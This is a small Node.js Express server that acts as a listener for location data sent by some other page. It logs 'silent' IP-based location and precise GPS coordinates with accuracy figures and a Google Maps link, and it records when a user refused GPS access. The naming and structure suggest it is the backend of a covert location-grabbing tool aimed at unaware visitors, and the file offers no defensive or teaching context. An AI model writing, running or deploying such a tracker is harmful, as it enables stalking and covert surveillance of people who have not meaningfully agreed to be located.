const express = require('express');
const cors = require('cors');
const app = express();

// Middleware
app.use(cors());
app.use(express.json());

// The "Listener" route
app.post('/log', (req, res) => {
    const data = req.body;
    const timestamp = new Date().toLocaleTimeString();

    console.log(`\n--- [INCOMING DATA @ ${timestamp}] ---`);
    
    if (data.type === "SILENT_IP_DATA") {
        console.log(`[IP INFO] City: ${data.city} | IP: ${data.ip}`);
        console.log(`[IP INFO] Approx Coords: ${data.approx_coords}`);
    } 
    else if (data.type === "PRECISE_GPS_DATA") {
        console.log(`[GPS ALERT] High Accuracy Obtained!`);
        console.log(`[GPS ALERT] Lat: ${data.lat}, Lng: ${data.lng}`);
        console.log(`[GPS ALERT] Accuracy: ${data.accuracy_meters} meters`);
        console.log(`[MAP LINK] https://www.google.com/maps?q=${data.lat},${data.lng}`);
    } 
    else {
        console.log(`[STATUS] User denied GPS or error occurred: ${data.error}`);
    }

    res.status(200).send({ received: true });
});

const PORT = 3000;
app.listen(PORT, '0.0.0.0', () => {
    console.log(`-----------------------------------------`);
    console.log(`SERVER ACTIVE ON PORT ${PORT}`);
    console.log(`Monitoring for incoming location pings...`);
    console.log(`-----------------------------------------`);
});